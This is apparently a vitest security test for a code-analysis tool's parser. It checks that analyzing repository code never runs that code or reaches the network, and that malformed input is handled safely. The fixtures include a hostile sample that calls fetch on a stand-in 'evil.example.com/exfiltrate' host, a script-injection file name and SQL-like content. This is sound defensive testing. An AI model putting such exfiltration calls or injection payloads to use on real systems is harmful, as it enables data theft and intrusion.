import { describe, expect, it, vi } from 'vitest';
import { analyzeSnapshot } from '../src/analyzer.js';
import { parseFileAst } from '../src/parser.js';

describe('SECURITY.md matrix — parser & worker isolation', () => {
  it('never executes repository code or makes outbound network calls during parsing', () => {
    const originalFetch = globalThis.fetch;
    const fetchSpy = vi.fn(() => {
      throw new Error('Network access must never occur');
    });
    globalThis.fetch = fetchSpy;
    globalThis.__patchworkExecuted = false;

    try {
      const hostileCode = [
        "import './helper.js';",
        'globalThis.__patchworkExecuted = true;',
        "fetch('https://evil.example.com/exfiltrate');",
        "throw new Error('MUST_NOT_RUN');"
      ].join('\n');

      const result = analyzeSnapshot([
        { id: '1', path: 'src/hostile.js', content: hostileCode },
        { id: '2', path: 'src/helper.js', content: 'export const ok = true;' }
      ]);

      expect(globalThis.__patchworkExecuted).toBe(false);
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(result.edges).toHaveLength(1);
    } finally {
      globalThis.fetch = originalFetch;
      delete globalThis.__patchworkExecuted;
    }
  });

  it('handles malformed AST, binary/invalid bytes, and SQL-like content safely', () => {
    const malformed = parseFileAst('src/<script>alert(1)</script>.js', '\u0000\ufffdSELECT * FROM snapshots; -- {{{');
    expect(malformed.syntaxErrors.length).toBeGreaterThan(0);
    expect(malformed.syntaxErrors[0].message).not.toContain('SELECT * FROM');
  });
});
